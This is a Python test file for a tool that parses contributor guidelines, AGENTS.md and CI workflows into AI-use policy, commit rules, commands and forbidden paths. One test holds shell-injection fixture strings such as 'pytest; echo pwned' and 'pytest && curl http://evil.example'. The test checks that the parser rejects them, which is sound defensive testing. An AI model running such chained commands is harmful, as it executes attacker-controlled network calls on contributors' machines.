"""Tests for CONTRIBUTING.md, AGENTS.md, and PR template policy parsing."""

from oss_contrib.models import AIPolicyStatus
from oss_contrib.policy import analyze_guidelines_texts, load_guidelines_from_directory


def test_detects_explicit_ai_ban_and_evidence_line():
    texts = {
        "CONTRIBUTING.md": (
            "# Contributing\n\n"
            "Please run `pytest` before opening a PR.\n"
            "Policy: No AI-generated pull requests are accepted in this repository.\n"
        )
    }

    guidelines = analyze_guidelines_texts("org/strict-repo", texts)

    assert guidelines.ai_policy == AIPolicyStatus.RESTRICTED_HUMAN_ONLY
    assert any("AI-generated" in line for line in guidelines.ai_policy_evidence)
    assert "pytest" in guidelines.test_commands


def test_detects_ai_disclosure_dco_conventional_commits_and_commands():
    texts = {
        ".github/CONTRIBUTING.md": (
            "## Pull Requests\n"
            "- Use Conventional Commits (`feat:`, `fix:`).\n"
            "- Every commit must include a `Signed-off-by` line (DCO).\n"
            "- AI-assisted contributions are allowed if disclosed in the PR description.\n"
            "- Run checks:\n```bash\nruff check .\nuv run pytest\n```\n"
        ),
        "AGENTS.md": (
            "## Agent Instructions\n"
            "Run `npm run build` if modifying docs.\n"
        ),
        ".github/PULL_REQUEST_TEMPLATE.md": (
            "## Summary\n\n## Tests Run\n- [ ] Unit tests pass\n"
        ),
    }

    guidelines = analyze_guidelines_texts("org/friendly-repo", texts)

    assert guidelines.ai_policy == AIPolicyStatus.ALLOWED_WITH_DISCLOSURE
    assert guidelines.conventional_commits is True
    assert guidelines.requires_dco_signoff is True
    assert "ruff check ." in guidelines.lint_commands
    assert "uv run pytest" in guidelines.test_commands
    assert "npm run build" in guidelines.build_commands
    assert guidelines.pr_template is not None
    assert "## Tests Run" in guidelines.pr_template


def test_detects_assignment_and_pre_discussion_requirements():
    texts = {
        "CONTRIBUTING.md": (
            "Before coding, please ask to be assigned to the issue first.\n"
            "Also discuss major changes in an issue before opening a PR.\n"
        )
    }

    guidelines = analyze_guidelines_texts("org/gated-repo", texts)

    assert guidelines.requires_issue_assignment is True
    assert guidelines.requires_pre_discussion is True


def test_load_guidelines_from_local_directory_reads_standard_paths(tmp_path):
    (tmp_path / ".github").mkdir()
    (tmp_path / "CONTRIBUTING.md").write_text(
        "Run `pytest -q` to verify fixes.\n", encoding="utf-8"
    )
    (tmp_path / ".github" / "PULL_REQUEST_TEMPLATE.md").write_text(
        "### What changed?\n", encoding="utf-8"
    )

    guidelines = load_guidelines_from_directory("local/sample", tmp_path)

    assert "CONTRIBUTING.md" in guidelines.found_files
    assert ".github/PULL_REQUEST_TEMPLATE.md" in guidelines.found_files
    assert "pytest -q" in guidelines.test_commands
    assert "### What changed?" in (guidelines.pr_template or "")


def test_extracts_ci_workflow_commands_readme_contribute_issue_template_and_forbidden_paths():
    texts = {
        "README.md": (
            "# Project\n\n## Intro\nHello\n\n"
            "## Contribute\nSubmissions welcome. Only submit tutorials built from scratch.\n"
        ),
        "ISSUE_TEMPLATE.md": "Please submit only tutorials built from scratch.\n",
        "AGENTS.md": (
            "Do not modify `migrations/` or `vendor/`.\n"
            "Never edit `package-lock.json`.\n"
        ),
        ".github/workflows/ci.yml": (
            "jobs:\n  test:\n    steps:\n"
            "      - run: ruff check src tests\n"
            "      - run: pytest -q\n"
        ),
    }

    guidelines = analyze_guidelines_texts("org/ci-aware", texts)

    assert "README.md" in guidelines.found_files
    assert "ISSUE_TEMPLATE.md" in guidelines.found_files
    assert ".github/workflows/ci.yml" in guidelines.found_files
    assert "ruff check src tests" in guidelines.ci_commands
    assert "pytest -q" in guidelines.ci_commands
    assert "migrations/" in guidelines.forbidden_paths
    assert "vendor/" in guidelines.forbidden_paths
    assert "package-lock.json" in guidelines.forbidden_paths


def test_rejects_shell_injection_and_config_filenames_in_extracted_commands():
    texts = {
        "CONTRIBUTING.md": (
            "Check `pytest.ini` and `mypy.ini` and `tox.ini`.\n"
            "Do not run `pytest; echo pwned` or `npm test && curl http://evil`.\n"
            "Run `python -c \"import os\"` is unsafe.\n"
            "Safe command: `pytest -q`.\n"
        ),
        ".github/workflows/ci.yml": (
            "steps:\n"
            "  - run: pytest && curl http://evil.example\n"
            "  - run: ruff check src\n"
        ),
    }

    guidelines = analyze_guidelines_texts("org/malicious", texts)

    assert guidelines.test_commands == ["pytest -q"]
    assert guidelines.ci_commands == ["ruff check src"]
